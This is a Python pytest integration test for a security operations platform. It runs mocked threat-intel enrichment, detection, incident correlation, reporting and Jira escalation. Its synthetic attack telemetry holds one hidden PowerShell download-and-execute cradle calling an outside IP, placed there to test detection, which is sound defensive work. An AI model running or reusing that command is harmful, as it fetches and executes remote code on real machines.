import json
import httpx
import pytest
from fastapi.testclient import TestClient

from app.main import app
from app.core.config import settings
from app.database.session import SessionLocal
from app.database.init_db import init_db
from app.models.event import SecurityEvent
from app.models.alert import Alert
from app.models.incident import Incident, IncidentEvent
from app.models.jira_ticket import JiraTicket, JiraComment
from app.models.threat_intel import ThreatIndicator, ThreatEnrichmentResult, ThreatPulse, EventIndicatorLink
from app.services.threat_intel.abuseipdb import AbuseIpdbProvider
from app.services.threat_intel.otx import OtxProvider
from app.services.threat_intel.engine import ThreatIntelEngine
from app.services.threat_intel.enricher import EventEnrichmentService
from app.services.jira.client import JiraCloudClient

client = TestClient(app)


@pytest.fixture(scope="module", autouse=True)
def ensure_db_migrated():
    db = SessionLocal()
    try:
        init_db(db)
    finally:
        db.close()


@pytest.fixture(scope="module")
def analyst_headers():
    res = client.post("/api/auth/login", data={"username": "analyst", "password": "AttackTrace2026!"})
    assert res.status_code == 200
    return {"Authorization": f"Bearer {res.json()['access_token']}"}


@pytest.fixture(autouse=True)
def clean_pipeline_state():
    db = SessionLocal()
    try:
        db.query(JiraComment).delete()
        db.query(JiraTicket).delete()
        db.query(IncidentEvent).delete()
        db.query(Incident).delete()
        db.query(Alert).delete()
        db.query(EventIndicatorLink).delete()
        db.query(ThreatEnrichmentResult).delete()
        db.query(ThreatIndicator).delete()
        db.query(ThreatPulse).delete()
        db.query(SecurityEvent).delete()
        db.commit()
    finally:
        db.close()


def test_ingestion_to_otx_enrichment_to_detection_to_correlation_to_jira(analyst_headers, monkeypatch):
    # 1. Seed cached AlienVault OTX + AbuseIPDB Threat Intel enrichment via mocked HTTP
    def abuse_handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            json={"data": {"abuseConfidenceScore": 95, "totalReports": 60, "countryCode": "NL"}},
        )

    def otx_handler(request: httpx.Request) -> httpx.Response:
        assert request.headers.get("X-OTX-API-KEY") == "otx-key"
        return httpx.Response(
            200,
            json={
                "pulse_info": {
                    "count": 5,
                    "pulses": [{"id": "p-77", "name": "APT Scanner IPs", "TLP": "amber", "tags": ["apt", "scanner"]}],
                }
            },
        )

    db = SessionLocal()
    try:
        ti_engine = ThreatIntelEngine(
            db,
            providers=[
                AbuseIpdbProvider(api_key="ab-key", enabled=True, transport=httpx.MockTransport(abuse_handler)),
                OtxProvider(api_key="otx-key", enabled=True, transport=httpx.MockTransport(otx_handler)),
            ],
        )
        # Pre-populate enrichment cache for 185.220.101.45
        ti_engine.lookup_indicator("185.220.101.45")
    finally:
        db.close()

    # 2. Verify TI hit alone on a benign informational event does NOT fabricate an alert or incident
    benign_payload = [
        {
            "timestamp": "2026-12-04T09:00:00Z",
            "source_type": "Firewall",
            "event_category": "Network",
            "event_id": "1001",
            "hostname": "EDGE-FW-01",
            "source_ip": "185.220.101.45",
            "severity": "Low",
            "event_description": "Informational firewall notice",
        }
    ]
    ing_benign = client.post(
        "/api/events/ingest/file",
        files={"file": ("benign.json", json.dumps(benign_payload).encode("utf-8"), "application/json")},
        headers=analyst_headers,
    )
    assert ing_benign.status_code == 200
    assert ing_benign.json()["total_ingested"] == 1

    # Enrich pending events using cached TI
    db = SessionLocal()
    try:
        ev = db.query(SecurityEvent).filter(SecurityEvent.hostname == "EDGE-FW-01").first()
        EventEnrichmentService(db).enrich_event(ev)
        assert ev.threat_intel_matches_count >= 1
    finally:
        db.close()

    det_benign = client.post("/api/alerts/run-detections", headers=analyst_headers)
    assert det_benign.status_code == 200
    assert det_benign.json()["alerts_generated"] == 0  # Rule-based detection did NOT fire on TI match alone!

    # 3. Ingest actual external successful logon (4624) + PowerShell DownloadString attack telemetry
    attack_events = [
        {
            "timestamp": "2026-12-04T10:00:00Z",
            "source_type": "windows_security",
            "event_category": "authentication",
            "event_id": "4624",
            "username": "jdoe",
            "hostname": "WKSTN-FIN-04",
            "source_ip": "185.220.101.45",
            "severity": "High",
            "event_description": "Windows Logon Success from external IP",
        },
        {
            "timestamp": "2026-12-04T10:02:00Z",
            "source_type": "sysmon",
            "event_category": "process",
            "event_id": "1",
            "username": "jdoe",
            "hostname": "WKSTN-FIN-04",
            "process_name": "powershell.exe",
            "parent_process_name": "WINWORD.EXE",
            "process_command_line": "powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.45/p.ps1')",
            "severity": "High",
            "event_description": "PowerShell Web Cradle launched from Word",
        },
    ]
    ing_atk = client.post(
        "/api/events/ingest/file",
        files={"file": ("attack.json", json.dumps(attack_events).encode("utf-8"), "application/json")},
        headers=analyst_headers,
    )
    assert ing_atk.status_code == 200
    assert ing_atk.json()["total_ingested"] == 2

    db = SessionLocal()
    try:
        for ev in db.query(SecurityEvent).filter(SecurityEvent.hostname == "WKSTN-FIN-04").all():
            EventEnrichmentService(db).enrich_event(ev)
    finally:
        db.close()

    # 4. Run detections -> alerts attach threat_intel_context without overwriting raw evidence
    det_atk = client.post("/api/alerts/run-detections", headers=analyst_headers)
    assert det_atk.status_code == 200
    assert det_atk.json()["alerts_generated"] >= 2

    alerts = client.get("/api/alerts", headers=analyst_headers).json()["items"]
    auth_alert = next(a for a in alerts if a["rule_code"] == "RULE-AUTH-002")
    assert "threat_intel_context" in auth_alert["evidence_details"]
    assert auth_alert["evidence_details"]["threat_intel_context"][0]["indicator_value"] == "185.220.101.45"

    # 5. Correlate into incident, verify incident enrichments, and record analyst relevance decision
    corr = client.post("/api/incidents/correlate", headers=analyst_headers)
    assert corr.status_code == 200
    assert corr.json()["incidents_created"] == 1
    inc_id = corr.json()["incidents"][0]["id"]

    enr_res = client.get(f"/api/incidents/{inc_id}/enrichments", headers=analyst_headers)
    assert enr_res.status_code == 200
    findings = enr_res.json()
    assert len(findings) >= 1
    link_id = findings[0]["link_id"]

    rel_res = client.patch(
        f"/api/threat-intel/event-matches/{link_id}",
        json={"analyst_relevance": "RELEVANT", "relevance_notes": "Confirmed external attacker infrastructure"},
        headers=analyst_headers,
    )
    assert rel_res.status_code == 200
    assert rel_res.json()["analyst_relevance"] == "RELEVANT"

    # Verify Markdown & PDF reports include OTX/TI indicator match & analyst relevance
    md_res = client.get(f"/api/reports/incidents/{inc_id}/markdown", headers=analyst_headers)
    assert md_res.status_code == 200
    md_text = md_res.json()["markdown"]
    assert "185.220.101.45" in md_text
    assert "RELEVANT" in md_text

    pdf_res = client.get(f"/api/reports/incidents/{inc_id}/pdf", headers=analyst_headers)
    assert pdf_res.status_code == 200
    assert pdf_res.content.startswith(b"%PDF")

    # 6. Escalate to Jira Cloud -> verify Jira payload receives indicator values & provider references
    monkeypatch.setattr(settings, "JIRA_BASE_URL", "https://attacktrace-secops.atlassian.net")
    monkeypatch.setattr(settings, "JIRA_USER_EMAIL", "secops@example.com")
    monkeypatch.setattr(settings, "JIRA_API_TOKEN", "tok-123")
    monkeypatch.setattr(settings, "JIRA_PROJECT_KEY", "AT")

    captured_jira_desc = []

    def jira_handler(request: httpx.Request) -> httpx.Response:
        if request.method == "POST" and request.url.path == "/rest/api/3/issue":
            body = json.loads(request.content.decode())
            captured_jira_desc.append(json.dumps(body["fields"]["description"]))
            return httpx.Response(201, json={"id": "9001", "key": "AT-55"})
        if request.method == "GET" and request.url.path == "/rest/api/3/issue/AT-55":
            return httpx.Response(
                200,
                json={
                    "id": "9001",
                    "key": "AT-55",
                    "fields": {
                        "project": {"key": "AT"},
                        "summary": "Escalated Incident",
                        "issuetype": {"name": "Task"},
                        "status": {"name": "Escalated", "statusCategory": {"name": "In Progress"}},
                        "priority": {"name": "Highest"},
                        "created": "2026-12-04T10:10:00Z",
                        "updated": "2026-12-04T10:10:00Z",
                    },
                },
            )
        return httpx.Response(404)

    mock_jira = JiraCloudClient(
        base_url=settings.JIRA_BASE_URL,
        user_email=settings.JIRA_USER_EMAIL,
        api_token=settings.JIRA_API_TOKEN,
        transport=httpx.MockTransport(jira_handler),
    )
    monkeypatch.setattr("app.services.jira.engine.JiraSyncEngine._build_client", lambda self: mock_jira)

    esc_res = client.post("/api/jira/escalate", json={"incident_id": inc_id}, headers=analyst_headers)
    assert esc_res.status_code == 200
    assert esc_res.json()["ticket"]["jira_issue_key"] == "AT-55"
    assert len(captured_jira_desc) == 1
    assert "185.220.101.45" in captured_jira_desc[0]
    assert "abuseipdb" in captured_jira_desc[0]
    assert "otx" in captured_jira_desc[0]
